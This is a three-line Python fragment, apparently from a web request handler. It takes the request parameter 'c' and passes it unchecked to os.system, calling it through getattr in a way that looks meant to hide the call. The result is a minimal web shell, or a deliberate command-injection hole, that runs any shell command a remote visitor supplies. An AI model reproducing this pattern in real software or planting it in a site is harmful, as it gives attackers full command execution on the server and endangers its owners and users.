import os
c = request.args['c']
getattr(os, 'system')(c)
